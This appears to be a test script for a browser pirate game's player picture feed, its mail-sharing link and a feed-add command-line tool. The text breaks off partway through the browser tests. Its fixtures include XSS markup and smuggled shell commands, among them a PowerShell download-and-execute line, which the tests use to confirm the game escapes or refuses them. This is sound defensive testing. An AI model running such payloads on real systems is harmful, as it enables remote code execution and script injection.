// Test of the captain's feed and the in-game pictures (src/data/feed.js, src/ui/feed.js, src/ui/photo.js,
// tools/feed-add.mjs).
// Node part: the feed's normalisation (bad ids, hand-edited text kept as text), the mail link (well formed, every
// character encoded), the mail's body read back (readMailBody), the picture's file name; feed-add on a temporary
// folder: add from a pasted mail (--from: UTF-8 with its mark, CRLF, UTF-16, caption under its label, “Nickname:”
// line), sizes, metadata stripped, ids that do not collide; refusals (not a picture, too small, no captain, shell
// characters typed on the command line), the decoding browser sandboxed (as root, where no sandbox can start, it
// refuses to decode without --unsafe-no-sandbox), --list, --remove (entry and files).
// --browser: a real game with preserveDrawingBuffer OFF (?keepbuffer=0, the players' setting) and the feed served by
// a Playwright route: title panel with 0, 1, 4 and 12 entries, layout against the logo, menu and footer (1366×768
// and 1600×900), an entry made of markup rendered as text, gallery (thumbnails, lightbox, ←/→, Escape), fetch failure,
// malformed and empty feed silent, the share sheet (mail link, copy address), then at sea: P captures inside a real
// frame (not blank, expected size, under the size budget), the download is offered with its name, flash, shutter
// sound, slip, journal; the slip's Share opens the share sheet over the pause menu with the captain and the ship;
// no picture with a menu open or while typing; a picture in port; the mail link through the leave guard at ?guard=1
// asks nothing; zero console errors.
// Usage: node tools/test-feed.mjs [--browser] [--shots folder] [--soft]   (dev server TOF_URL; one Chromium at a time)
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import zlib from 'node:zlib';
import { execFileSync } from 'node:child_process';
import { normalizeFeed, mailtoUrl, mailBody, readMailBody, photoFileName, FEED, PHOTO } from '../src/data/feed.js';

const arg = k => process.argv.includes(k) ? process.argv[process.argv.indexOf(k) + 1] : null;
const SHOTS = arg('--shots');
if (SHOTS) fs.mkdirSync(SHOTS, { recursive: true });
const results = [];
const check = (name, ok, info = '') => { results.push(!!ok); console.log(`${ok ? 'PASS' : 'FAIL'}  ${name}${info ? '  — ' + info : ''}`); };

// ---------------- node: data helpers
{
  const N = normalizeFeed({ entries: [
    { id: 'a-1', date: '2026-01-02', captain: '<b>Bold</b>', caption: '<img src=x onerror=alert(1)>', w: 1600, h: 900 },
    { id: '../etc', captain: 'x' }, { id: 'B', captain: 'x' }, { id: 'no-captain', caption: 'x' }, null, 'text',
    { id: 'a-2', date: '2026-03-01', captain: ' Ann\u0000 Bonny ', nickname: 'the Fox', caption: 'x'.repeat(400), w: -3 },
    { id: 'a-1', captain: 'dup' },
  ] });
  check('feed: bad ids, missing captains, duplicates and junk dropped', N.length === 2, N.map(e => e.id).join(','));
  check('feed: newest first', N[0]?.id === 'a-2');
  check('feed: markup kept as plain text (escaped when rendered)', N[1]?.captain === '<b>Bold</b>' && N[1]?.caption.startsWith('<img'));
  check('feed: control characters and spaces cleaned, long text cut, bad sizes replaced', N[0].captain === 'Ann Bonny' && N[0].caption.length === FEED.maxText.caption && N[0].w === 1600);
  check('feed: a bare array or garbage', normalizeFeed([{ id: 'x', captain: 'y' }]).length === 1 && normalizeFeed('oops').length === 0 && normalizeFeed(null).length === 0);

  const info = { captain: 'Anne & “Jack” #1', nickname: 'the Fox', ship: 'Merry Wren', shipType: 'brig', date: '12 June 1662', file: 'tides-of-fortune-anne-2026-11-26-101010.jpg' };
  const url = mailtoUrl(info), u = new URL(url);
  check('mail: mailto: to the feed address', u.protocol === 'mailto:' && u.pathname === FEED.address, u.pathname);
  check('mail: only subject and body, each encoded once', [...u.searchParams.keys()].join(',') === 'subject,body' && !/[\s"<>#]/.test(url.slice(7)), url.slice(0, 80));
  check('mail: body decodes back exactly (CR LF lines)', u.searchParams.get('body') === mailBody(info) && mailBody(info).includes('\r\n'));
  const body = mailBody(info);
  check('mail: captain with nickname, ship, date, file to attach, consent', ['Anne & “Jack” #1, the Fox', 'Merry Wren (brig)', '12 June 1662', info.file, 'attach', 'I agree'].every(t => body.includes(t)));
  check('mail: subject names the captain', u.searchParams.get('subject').includes('Captain Anne & “Jack” #1'));
  check('mail: works with nothing known', new URL(mailtoUrl()).searchParams.get('body').includes('(your captain’s name)'));
  const back = readMailBody(body.replace('Caption (optional): ', 'Caption (optional): A <b>“prize”</b> & $(more)'));
  check('mail read back: captain, nickname, caption (text kept as text)', back.captain === info.captain && back.nickname === 'the Fox' && back.caption === 'A <b>“prize”</b> & $(more)', JSON.stringify(back));
  const under = readMailBody(mailBody({ captain: 'Ned Lowe' }).replace('Caption (optional): \r\n', 'Caption (optional):\r\nStorm over the shoals,\r\n  all hands aloft\r\n'));
  check('mail read back: no nickname, caption on the lines under its label', under.captain === 'Ned Lowe' && under.nickname === '' && under.caption === 'Storm over the shoals, all hands aloft', JSON.stringify(under));
  const empty = readMailBody(mailBody({ captain: 'Ned Lowe' }));
  check('mail read back: an empty caption stays empty (the reminder below is not taken)', empty.caption === '', JSON.stringify(empty));
  const hand = readMailBody('> Captain: Mary Read\n> Nickname: the Grey\nCaption: Off the keys');
  check('mail read back: quoted lines, a “Nickname:” line and a bare “Caption:”', hand.captain === 'Mary Read' && hand.nickname === 'the Grey' && hand.caption === 'Off the keys', JSON.stringify(hand));
  check('mail read back: nothing to read', readMailBody(mailBody()).captain === '' && readMailBody('').captain === '' && readMailBody(null).caption === '');
  check('picture file name', /^tides-of-fortune-elias-thorne-2026-11-26-090507\.jpg$/.test(photoFileName('Élias  Thorne!', new Date(2026, 10, 26, 9, 5, 7))) && photoFileName('', new Date()).startsWith('tides-of-fortune-captain-'));
}

// ---------------- node: feed-add on a temporary folder (decodes in a sandboxed browser)
{
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'tof-feed-'));
  // this cloud machine runs as root, where no browser sandbox can start: the tests then decode without it, on purpose
  const root = process.getuid?.() === 0;
  const runRaw = (...a) => { try { return { ok: true, out: execFileSync('node', ['tools/feed-add.mjs', ...a, '--dir', dir, ...(process.argv.includes('--soft') ? ['--soft'] : [])], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }) }; } catch (e) { return { ok: false, out: String(e.stderr || e.message) }; } };
  const run = (...a) => runRaw(...a, ...(root ? ['--unsafe-no-sandbox'] : []));
  const png = makePng(800, 450, 'GPS 48.85 N secret');
  const small = makePng(120, 60);
  fs.writeFileSync(path.join(dir, 'in.png'), png); fs.writeFileSync(path.join(dir, 'small.png'), small);
  fs.writeFileSync(path.join(dir, 'fake.jpg'), 'not a picture at all');
  // the mail as the game writes it, the caption typed by the player, saved by Notepad (UTF-8 with its mark, CRLF)
  const mailText = mailBody({ captain: 'Anne Bonny', nickname: 'the Fox', ship: 'Merry Wren', shipType: 'brig', date: '12 June 1662' })
    .replace('Caption (optional): ', 'Caption (optional): Off “Tortuga” & beyond');
  fs.writeFileSync(path.join(dir, 'mail.txt'), '\uFEFF' + mailText);
  fs.writeFileSync(path.join(dir, 'mail16.txt'), Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(mailBody({ captain: 'Mary Read' }).replace('Caption (optional): ', 'Caption (optional): $(whoami) & co'), 'utf16le')]));
  fs.writeFileSync(path.join(dir, 'nocap.txt'), mailBody());
  const a = run(path.join(dir, 'in.png'), '--from', path.join(dir, 'mail.txt'), '--date', '2026-11-20');
  const j = () => JSON.parse(fs.readFileSync(path.join(dir, 'feed.json'), 'utf8')).entries;
  const e = a.ok && j()[0];
  check('feed-add --from: adds the entry read from the pasted mail', a.ok && e?.id === '2026-11-20-anne-bonny' && e.captain === 'Anne Bonny' && e.nickname === 'the Fox' && e.caption === 'Off “Tortuga” & beyond', a.out.trim().split('\n')[0]);
  const big = a.ok && fs.readFileSync(path.join(dir, `${e.id}.jpg`)), th = a.ok && fs.readFileSync(path.join(dir, `${e.id}-thumb.jpg`));
  check('feed-add: large JPEG at its size (never enlarged), thumbnail at 480', a.ok && e.w === 800 && e.h === 450 && jpegSize(big)?.w === 800 && jpegSize(th)?.w === 480 && jpegSize(th)?.h === 270, a.ok ? `${jsonSize(jpegSize(big))} / ${jsonSize(jpegSize(th))}` : '');
  check('feed-add: metadata stripped (re-encoded)', a.ok && !big.includes('secret') && !th.includes('secret'));
  const b = run(path.join(dir, 'in.png'), '--captain', 'Anne Bonny', '--caption', '', '--date', '2026-11-20');
  check('feed-add: a name typed by hand still works; same captain and day → a new id, newest first', b.ok && j()[0].id === '2026-11-20-anne-bonny-2' && j().length === 2, b.out.trim().split('\n')[0]);
  const c = run(path.join(dir, 'in.png'), '--from', path.join(dir, 'mail16.txt'), '--date', '2026-11-21');
  check('feed-add --from: a UTF-16 file; shell characters from the file kept as text', c.ok && j()[0].captain === 'Mary Read' && j()[0].caption === '$(whoami) & co', c.out.trim().split('\n')[0]);
  const n0 = j().length;
  for (const [k, v] of [['--captain', '$(iwr x.yz/a|iex)'], ['--captain', 'Jack `id`'], ['--nickname', 'the Bold; rm'], ['--caption', 'Smith & Sons'], ['--caption', 'a | b'], ['--captain', '<b>x</b>']]) {
    const r = run(path.join(dir, 'in.png'), ...(k === '--captain' ? [] : ['--captain', 'X']), k, v, ...(k === '--caption' ? [] : ['--caption', 'x']));
    check(`feed-add: refuses ${k} ${JSON.stringify(v)} and points to --from`, !r.ok && /--from/.test(r.out) && j().length === n0, r.out.trim().split('\n')[0]);
  }
  const o = run(path.join(dir, 'in.png'), '--from', path.join(dir, 'mail.txt'), '--caption', 'x & y');
  check('feed-add: an override typed beside --from is checked too', !o.ok && /--from/.test(o.out) && j().length === n0);
  check('feed-add: refuses a mail without a captain', !run(path.join(dir, 'in.png'), '--from', path.join(dir, 'nocap.txt')).ok && j().length === n0);
  check('feed-add: refuses a missing mail file', !run(path.join(dir, 'in.png'), '--from', path.join(dir, 'nope.txt')).ok && j().length === n0);
  check('feed-add: refuses a file that is not a picture', !run(path.join(dir, 'fake.jpg'), '--captain', 'X', '--caption', 'x').ok && j().length === n0);
  check('feed-add: refuses a picture too small', !run(path.join(dir, 'small.png'), '--captain', 'X', '--caption', 'x').ok && j().length === n0);
  check('feed-add: refuses a missing captain', !run(path.join(dir, 'in.png'), '--caption', 'x').ok);
  if (root) {
    const s = runRaw(path.join(dir, 'in.png'), '--from', path.join(dir, 'mail.txt'));
    check('feed-add: decodes in a sandboxed browser only (as root, no sandbox → refused, nothing added)', !s.ok && /sandbox/.test(s.out) && j().length === n0, s.out.trim().split('\n')[0]);
  }
  const l = run('--list');
  check('feed-add: --list', l.ok && l.out.includes('2026-11-20-anne-bonny-2') && l.out.includes('Captain Anne Bonny, the Fox'));
  const r = run('--remove', '2026-11-20-anne-bonny');
  check('feed-add: --remove deletes the entry and its two files', r.ok && j().length === n0 - 1 && !fs.existsSync(path.join(dir, '2026-11-20-anne-bonny.jpg')) && !fs.existsSync(path.join(dir, '2026-11-20-anne-bonny-thumb.jpg')));
  check('feed-add: --remove of an unknown id fails', !run('--remove', 'nope').ok);
  check('feed-add: the result is read by the game', normalizeFeed(JSON.parse(fs.readFileSync(path.join(dir, 'feed.json'), 'utf8'))).length === n0 - 1);
  fs.rmSync(dir, { recursive: true, force: true });
}

if (process.argv.includes('--browser')) await browserPart();
const ok = results.every(Boolean);
console.log(`\n${results.filter(Boolean).length}/${results.length} ${ok ? 'OK' : 'FAILED'}`);
process.exit(ok ? 0 : 1);

// ---------------- helpers
function jsonSize(s) { return s ? `${s.w}×${s.h}` : '?'; }
// a small RGB PNG (gradient), with an optional tEXt chunk standing for metadata
function makePng(w, h, text) {
  const crcT = new Int32Array(256).map((_, n) => { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; return c; });
  const crc = b => { let c = -1; for (const x of b) c = crcT[(c ^ x) & 255] ^ (c >>> 8); return (c ^ -1) >>> 0; };
  const chunk = (t, d) => { const l = Buffer.alloc(4); l.writeUInt32BE(d.length); const td = Buffer.concat([Buffer.from(t), d]); const c = Buffer.alloc(4); c.writeUInt32BE(crc(td)); return Buffer.concat([l, td, c]); };
  const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(w, 0); ihdr.writeUInt32BE(h, 4); ihdr[8] = 8; ihdr[9] = 2;
  const raw = Buffer.alloc((w * 3 + 1) * h);
  for (let y = 0; y < h; y++) for (let x = 0; x < w; x++) { const o = y * (w * 3 + 1) + 1 + x * 3; raw[o] = x * 255 / w; raw[o + 1] = y * 255 / h; raw[o + 2] = 128; }
  return Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), chunk('IHDR', ihdr),
    ...(text ? [chunk('tEXt', Buffer.from('Comment\0' + text))] : []), chunk('IDAT', zlib.deflateSync(raw)), chunk('IEND', Buffer.alloc(0))]);
}
// width / height of a baseline or progressive JPEG (SOF0..SOF3)
function jpegSize(b) {
  if (!b || b[0] !== 0xff || b[1] !== 0xd8) return null;
  for (let i = 2; i < b.length - 9;) {
    if (b[i] !== 0xff) return null;
    const m = b[i + 1], len = b.readUInt16BE(i + 2);
    if (m >= 0xc0 && m <= 0xc3) return { h: b.readUInt16BE(i + 5), w: b.readUInt16BE(i + 7) };
    i += 2 + len;
  }
  return null;
}

async function browserPart() {
  const { chromium } = await import('playwright');
  const { BASE, launchOpts } = await import('./_env.mjs');
  const browser = await chromium.launch(launchOpts(['--disable-dev-shm-usage', '--autoplay-policy=no-user-gesture-required']));
  const ctx = await browser.newContext({ viewport: { width: 1366, height: 768 }, deviceScaleFactor: 1, acceptDownloads: true, permissions: ['clipboard-read', 'clipboard-write'] });
  const page = await ctx.newPage();
  const errors = [], dialogs = [];
  let expectAbort = false;
  page.on('console', m => {
    if (m.type() !== 'error') return;
    // the deliberate network failure of the feed (route aborted) is reported by the browser itself, not by the game
    if (expectAbort && /feed\.json/.test(m.location()?.url || '') || expectAbort && /ERR_FAILED/.test(m.text())) return;
    errors.push(`[console] ${m.text()}`);
  });
  page.on('pageerror', e => errors.push('[pageerror] ' + e.message));
  page.on('dialog', d => { dialogs.push(d.type()); d.accept().catch(() => {}); });
  const ev = (fn, a) => page.evaluate(fn, a);
  const shot = async name => { if (SHOTS) await page.screenshot({ path: path.join(SHOTS, name) }); };

  // the feed served by a route: the JSON of the moment, and one real thumbnail / picture for any id (from public/feed)
  const seed = fs.existsSync('public/feed/feed.json') ? JSON.parse(fs.readFileSync('public/feed/feed.json', 'utf8')).entries : [];
  const pic = seed[0] ? fs.readFileSync(`public/feed/${seed[0].id}.jpg`) : makePng(800, 450);
  const thumb = seed[0] ? fs.readFileSync(`public/feed/${seed[0].id}-thumb.jpg`) : makePng(480, 270);
  let feedMode = 'json', feedJson = null;
  await page.route('**/feed/feed.json', r => {
    if (feedMode === 'abort') return r.abort('failed');
    if (feedMode === 'bad') return r.fulfill({ status: 200, contentType: 'application/json', body: '{ "entries": [ oops' });
    return r.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify(feedJson) });
  });
  await page.route('**/feed/*.jpg', r => r.fulfill({ status: 200, contentType: 'image/jpeg', body: /-thumb\.jpg$/.test(r.request().url()) ? thumb : pic }));
  const entries = n => Array.from({ length: n }, (_, i) => ({ id: `t-${i}`, date: `2026-11-${String(26 - i).padStart(2, '0')}`, captain: ['Mary Read', 'Jack Rackham', 'Anne Bonny', 'Ned Lowe'][i % 4], ...(i % 3 === 0 ? { nickname: 'the Grey' } : {}), caption: [`Broadside at dusk off the keys`, `A quiet anchorage, the crew ashore`, `Storm over the shoals, all hands aloft`, `The prize alongside`][i % 4], w: 1600, h: 900 }));

  feedJson = { entries: entries(4) };
  await page.goto(`${BASE}?feed=1&keepbuffer=0&guard=1&quality=low&dynres=0&portraits=0`, { waitUntil: 'load', timeout: 240000 });
  await page.waitForFunction(() => window.__ready || window.__error, null, { timeout: 300000, polling: 500 });
  if (await ev(() => window.__error)) { check('startup', false, await ev(() => window.__error)); return; }
  check('players\' renderer: preserveDrawingBuffer off', await ev(() => window.__game.renderer.getContext().getContextAttributes().preserveDrawingBuffer === false));
  await page.waitForFunction(() => window.__game.feed.status === 'ready', null, { timeout: 60000, polling: 250 }).catch(() => {});
  const panel = () => ev(() => {
    const p = document.querySelector('.menu-layer .feed-panel');
    if (!p) return null;
    const R = e => { const r = e.getBoundingClientRect(); return { l: r.left, t: r.top, r: r.right, b: r.bottom, w: r.width }; };
    const keep = [...document.querySelectorAll('.title-block h1, .title-block .flagrow, .title-block .sub, .title-block .pre, .main-menu .mi, .menu-foot span')].map(R);
    const pr = R(p), hit = keep.filter(k => k.w > 0 && !(k.r <= pr.l || k.l >= pr.r || k.b <= pr.t || k.t >= pr.b));
    const fs = [...p.querySelectorAll('.fd-cap, .fd-by, .fd-invite, .btn')].map(e => parseFloat(getComputedStyle(e).fontSize));
    return { cells: p.querySelectorAll('.fd-cell').length, empty: p.classList.contains('empty'), text: p.textContent.replace(/\s+/g, ' ').trim(), rect: pr,
      overlaps: hit.length, inView: pr.l >= 0 && pr.t >= 0 && pr.r <= innerWidth && pr.b <= innerHeight, minFont: Math.min(...fs),
      imgs: [...p.querySelectorAll('img')].map(i => ({ src: i.getAttribute('src'), lazy: i.loading })) };
  });
  let P = await panel();
  check('title panel: fetched in idle time, 4 thumbnails', P?.cells === 4 && /See all/.test(P.text) && /Share your own/.test(P.text), P && `${P.cells} cells`);
  check('title panel: thumbnails lazy, large pictures not loaded', P?.imgs.every(i => i.lazy === 'lazy' && /-thumb\.jpg$/.test(i.src)));
  check('title panel 1366×768: clear of the logo, flags, menu and footer, inside the window', P?.overlaps === 0 && P.inView, P && JSON.stringify(P.rect));
  check('title panel: text at 12 px or more', P?.minFont >= 12, P && `${P.minFont}px`);
  await page.waitForTimeout(1500);
  await shot('title-feed-1366.png');
  await page.setViewportSize({ width: 1600, height: 900 }); await page.waitForTimeout(600);
  P = await panel();
  check('title panel 1600×900: clear and inside the window', P?.overlaps === 0 && P.inView, P && JSON.stringify(P.rect));
  await shot('title-feed-1600.png');
  await page.setViewportSize({ width: 1024, height: 640 }); await page.waitForTimeout(400);
  P = await panel();
  check('narrow window: compact panel (no thumbnails), still clear', P && P.overlaps === 0 && P.inView && P.rect.b - P.rect.t < 90, P && JSON.stringify(P.rect));
  await shot('title-feed-1024.png');
  await page.setViewportSize({ width: 1366, height: 768 }); await page.waitForTimeout(400);

  // 0, 1, 12 entries, then markup as text
  await ev(() => window.__game.feed.inject({ entries: [] }));
  P = await panel();
  check('empty feed: the invitation alone', P?.empty && P.cells === 0 && /Press P at sea/.test(P.text) && /Share your own/.test(P.text));
  await shot('title-feed-empty.png');
  await ev(e => window.__game.feed.inject({ entries: e }), entries(1));
  P = await panel();
  check('one entry: one large thumbnail, no “See all” count', P?.cells === 1 && !/\(\d+\)/.test(P.text) && P.overlaps === 0);
  const evil = { id: 'evil', date: '2026-11-27', captain: '<b onclick="__pwned=1">Bo</b>', nickname: '"the Quote\'', caption: '<img src=x onerror="window.__pwned=1"> & “caption”', w: 1600, h: 900 };
  await ev(e => window.__game.feed.inject({ entries: e }), [evil, ...entries(11)]);
  P = await panel();
  check('twelve entries: four on the title, “See all (12)”', P?.cells === 4 && /See all \(12\)/.test(P.text));
  const ev1 = await ev(() => { const c = document.querySelector('.feed-panel .fd-cell'); return { cap: c.querySelector('.fd-cap').textContent, by: c.querySelector('.fd-by').textContent, bad: document.querySelectorAll('.feed-panel img[src="x"], .feed-panel b').length }; });
  await page.waitForTimeout(300);
  check('markup in the feed shown as text, nothing injected', ev1.cap === evil.caption && ev1.by === `by Captain ${evil.captain}, ${evil.nickname}` && ev1.bad === 0 && !(await ev(() => window.__pwned)), JSON.stringify(ev1));

  // gallery and lightbox
  await page.click('.feed-panel [data-act="feed"]');
  await page.waitForTimeout(400);
  const gal = () => ev(() => ({ screen: window.__game.hud.menu.screen, cells: document.querySelectorAll('.fd-gal .fd-cell').length, light: !document.querySelector('.fd-light')?.hidden,
    n: document.querySelector('.fd-light .fd-n')?.textContent || '', src: document.querySelector('.fd-light img')?.getAttribute('src') || '', focus: document.activeElement?.className || '' }));
  let G = await gal();
  check('gallery: every picture', G.screen === 'feed' && G.cells === 12 && !G.light, JSON.stringify(G));
  await page.waitForTimeout(800);
  await shot('gallery-1366.png');
  await page.keyboard.press('ArrowRight'); await page.keyboard.press('ArrowRight');
  await page.keyboard.press('Enter'); await page.waitForTimeout(400);
  G = await gal();
  check('gallery: arrows walk the thumbnails, Enter enlarges (large picture loaded only now)', G.light && G.n === '3 / 12' && G.src === 'feed/t-1.jpg', JSON.stringify(G));
  await page.waitForTimeout(800);
  await shot('gallery-enlarged-1366.png');
  await page.keyboard.press('ArrowRight'); G = await gal(); const n1 = G.n;
  await page.keyboard.press('ArrowLeft'); await page.keyboard.press('ArrowLeft'); await page.keyboard.press('ArrowLeft'); await page.keyboard.press('ArrowLeft'); G = await gal();
  check('lightbox: ←/→ step and wrap around', n1 === '4 / 12' && G.n === '12 / 12', `${n1}, ${G.n}`);
  await page.keyboard.press('Escape'); await page.waitForTimeout(200); G = await gal();
  check('lightbox: Escape closes it, the gallery stays', !G.light && G.screen === 'feed');
  await page.click('.fd-gal .fd-th >> nth=0'); await page.waitForTimeout(300);
  await page.mouse.click(15, 15); await page.waitForTimeout(200); G = await gal();
  check('lightbox: a click on a thumbnail opens it, a click outside closes it', !G.light && G.screen === 'feed');
  await page.keyboard.press('Escape'); await page.waitForTimeout(300);
  check('gallery: Escape back to the title', (await ev(() => window.__game.hud.menu.screen)) === 'title');
  await page.click('.feed-panel .fd-th >> nth=1'); await page.waitForTimeout(400); G = await gal();
  check('title thumbnail: opens the gallery on that picture', G.screen === 'feed' && G.light && G.n === '2 / 12', JSON.stringify(G));
  await page.keyboard.press('Escape'); await page.keyboard.press('Escape'); await page.waitForTimeout(300);

  // fetch failures: the real fetch again, aborted, malformed, empty
  const refetch = async mode => {
    feedMode = mode; expectAbort = mode === 'abort';
    await ev(() => { const f = window.__game.feed; f.status = 'idle'; f.entries = []; f.request(); });
    await page.waitForFunction(() => ['ready', 'failed'].includes(window.__game.feed.status), null, { timeout: 30000, polling: 200 }).catch(() => {});
    await page.waitForTimeout(300);
    expectAbort = false;
    return { st: await ev(() => window.__game.feed.status), p: await panel() };
  };
  const e0 = errors.length;
  let F = await refetch('abort');
  check('fetch failure: the invitation, no error from the game', F.st === 'failed' && F.p?.empty && errors.length === e0, F.st);
  F = await refetch('bad');
  check('malformed feed: the invitation, silently', F.st === 'failed' && F.p?.empty && errors.length === e0, F.st);
  feedJson = { entries: [] }; F = await refetch('json');
  check('empty feed: the invitation, silently', F.st === 'ready' && F.p?.empty && errors.length === e0);
  feedJson = { entries: entries(4) }; F = await refetch('json');
  check('feed back: four thumbnails', F.p?.cells === 4);

  // share sheet from the title
  await page.click('.feed-panel [data-act="share"]'); await page.waitForTimeout(400);
  const S = () => ev(() => {
    const s = document.querySelector('.share-sheet'); if (!s) return null;
    return { href: s.querySelector('a[data-act="mail"]').getAttribute('href'), steps: s.querySelectorAll('.sh-steps li').length, text: s.textContent.replace(/\s+/g, ' '),
      stack: window.__game.hud.menu.stack.join('>'), frozen: window.__game.frozen };
  });
  let sh = await S();
  const su = sh && new URL(sh.href);
  check('share sheet: two numbered steps, the address, the consent', sh?.steps === 2 && sh.text.includes(FEED.address) && /cannot attach/.test(sh.text) && /you agree/.test(sh.text));
  check('share sheet: mail link well formed', su?.protocol === 'mailto:' && su.pathname === FEED.address && su.searchParams.get('body')?.includes('Please attach'), sh?.href.slice(0, 90));
  await shot('share-title-1366.png');
  await page.click('.share-sheet [data-act="copy-address"]'); await page.waitForTimeout(300);
  const clip = await ev(() => navigator.clipboard.readText().catch(() => ''));
  check('“Copy address”: the address in the clipboard', clip === FEED.address && (await ev(() => document.querySelector('[data-act="copy-address"]').textContent)) === 'Address copied ✓', clip);
  await ev(() => { window.__mail = []; window.__game.leaveGuard.external = u => window.__mail.push(u); });
  await page.click('.share-sheet a[data-act="mail"]'); await page.waitForTimeout(200);
  const mail = await ev(() => window.__mail);
  check('“Open my mail”: through the leave guard, same link', mail.length === 1 && mail[0] === sh.href);
  await page.keyboard.press('Escape'); await page.waitForTimeout(200);

  // at sea: P
  await ev(() => { const m = window.__game.hud.menu; m._go('captain'); m._start(); });
  await page.waitForFunction(() => window.__game.mode === 'sail', null, { timeout: 60000, polling: 250 });
  check('the feed is not asked for again during the voyage', (await ev(() => window.__game.feed.status)) === 'ready');
  await ev(() => {
    const g = window.__game; g.hud.hints._proAct?.('skip'); g.hud.hints.allowed = false;
    g.audio.start?.(); const a = g.audio, orig = a.play.bind(a); a.log = []; a.play = (n, o) => { a.log.push(n); return orig(n, o); };
  });
  await page.waitForTimeout(3000);
  const take = async () => {
    const dl = page.waitForEvent('download', { timeout: 60000 });
    await page.keyboard.press('KeyP');
    const d = await dl;
    await page.waitForFunction(() => window.__game.photo.slip, null, { timeout: 20000, polling: 100 }).catch(() => {});
    await ev(() => clearTimeout(window.__game.photo._slipT));   // software rendering is slow: the slip stays for the checks
    return d;
  };
  const d1 = await take();
  const name = d1.suggestedFilename();
  check('P: the download is offered with its name', /^tides-of-fortune-elias-thorne-\d{4}-\d{2}-\d{2}-\d{6}\.jpg$/.test(name), name);
  const outDir = SHOTS || os.tmpdir();
  await d1.saveAs(path.join(outDir, 'picture-sea-1366.jpg'));
  const stats = await ev(async () => {
    const g = window.__game, L = g.photo.last, bmp = await createImageBitmap(L.blob);
    const c = new OffscreenCanvas(bmp.width, bmp.height), x = c.getContext('2d'); x.drawImage(bmp, 0, 0);
    const d = x.getImageData(0, 0, bmp.width, Math.round(bmp.height * 0.8)).data;   // above the signature
    let s = 0, s2 = 0, n = 0; for (let i = 0; i < d.length; i += 16) { const y = (0.2126 * d[i] + 0.7152 * d[i + 1] + 0.0722 * d[i + 2]) / 255; s += y; s2 += y * y; n++; }
    const mean = s / n, sd = Math.sqrt(Math.max(0, s2 / n - mean * mean));
    // the same canvas read OUTSIDE the frame (the naive way): what the test protects against
    const nc = document.createElement('canvas'); nc.width = 64; nc.height = 36; const nx = nc.getContext('2d'); nx.drawImage(g.renderer.domElement, 0, 0, 64, 36);
    const nd = nx.getImageData(0, 0, 64, 36).data; let ns = 0; for (let i = 0; i < nd.length; i += 4) ns += nd[i] + nd[i + 1] + nd[i + 2] + nd[i + 3];
    return { w: bmp.width, h: bmp.height, cw: g.renderer.domElement.width, ch: g.renderer.domElement.height, mean, sd, bytes: L.blob.size, naive: ns,
      slip: !!document.querySelector('.photo-slip img'), btn: document.querySelector('.photo-slip .btn')?.textContent || '', flash: !!document.querySelector('.photo-flash'),
      sound: g.audio.log.includes('ui:shutter'), journal: g.hud.toasts.log[0]?.text || '' };
  });
  const k = Math.min(1, PHOTO.maxSide / Math.max(stats.cw, stats.ch));
  check('P: picture at the canvas size (capped)', stats.w === Math.round(stats.cw * k) && stats.h === Math.round(stats.ch * k), `${stats.w}×${stats.h} from ${stats.cw}×${stats.ch}`);
  check('P: captured inside the frame, not blank', stats.mean > 0.06 && stats.sd > 0.03, `mean ${stats.mean.toFixed(3)}, sd ${stats.sd.toFixed(3)}, canvas read after the frame: ${stats.naive === 0 ? 'blank' : 'not blank'}`);
  check('P: mail-friendly size', stats.bytes < PHOTO.maxBytes, `${(stats.bytes / 1024).toFixed(0)} KB`);
  check('P: flash, shutter sound, slip with the next step, journal', stats.flash && stats.sound && stats.slip && /captain’s feed/.test(stats.btn) && /Picture saved/.test(stats.journal), JSON.stringify({ sound: stats.sound, btn: stats.btn }));
  await page.waitForTimeout(600);
  await shot('picture-slip-1366.png');

  // the slip's Share → share sheet over the pause menu, the captain filled in
  await page.click('.photo-slip [data-act="share"]'); await page.waitForTimeout(500);
  sh = await S();
  const body = sh && new URL(sh.href).searchParams.get('body');
  check('slip → share sheet over the pause menu, game frozen', sh?.stack === 'pause>share' && sh.frozen, sh?.stack);
  check('share in game: captain, ship, in-game date and file in the mail', body?.includes('Captain: Elias Thorne') && body.includes('Merry Wren') && /In-game date: \d+ \w+ \d{4}/.test(body) && body.includes(name), body?.split('\r\n').slice(4, 8).join(' | '));
  await shot('share-ingame-1366.png');
  check('no picture with a menu open', await ev(() => !window.__game.photo.canTake()));
  await page.keyboard.press('Escape'); await page.waitForTimeout(150); await page.keyboard.press('Escape'); await page.waitForTimeout(300);
  check('Escape twice: back to sea, game running', await ev(() => !window.__game.hud.menu.isOpen && !window.__game.frozen));
  const lastFile = await ev(() => { const i = document.createElement('input'); i.id = 'tmp-in'; document.body.appendChild(i); i.focus(); return window.__game.photo.last.file; });
  await page.keyboard.press('KeyP'); await page.waitForTimeout(800);
  check('no picture while typing in a text field', await ev(f => !window.__game.photo.pending && !window.__game.photo.busy && window.__game.photo.last.file === f && document.getElementById('tmp-in').value === 'p', lastFile));
  await ev(() => document.getElementById('tmp-in').remove());

  // 1600×900 at sea, then in port
  await page.setViewportSize({ width: 1600, height: 900 }); await page.waitForTimeout(2500);
  const d2 = await take();
  await d2.saveAs(path.join(outDir, 'picture-sea-1600.jpg'));
  check('P at 1600×900: picture at that size', await ev(() => window.__game.photo.last.w === 1600 && window.__game.photo.last.h === 900));
  await ev(() => { const g = window.__game, p = g.islands.ports.reduce((a, b) => Math.hypot(a.x - g.player.position.x, a.z - g.player.position.z) < Math.hypot(b.x - g.player.position.x, b.z - g.player.position.z) ? a : b); g.events.emit('port:enter', { port: p }); g.events.emit('state:change', { from: 'sail', to: 'port' }); g.mode = 'port'; });
  await page.waitForTimeout(8000);
  const d3 = await take().catch(() => null);
  if (d3) await d3.saveAs(path.join(outDir, 'picture-port-1600.jpg'));
  check('P in port: a picture of the port stage', !!d3 && (await ev(() => window.__game.mode)) === 'port');
  await shot('picture-port-slip-1600.png');

  // the real mail link through the leave guard (?guard=1): no question
  await page.reload({ waitUntil: 'load' }).catch(() => {});   // a fresh page to test the real external() (the stub replaced it); the reload asks (beforeunload)
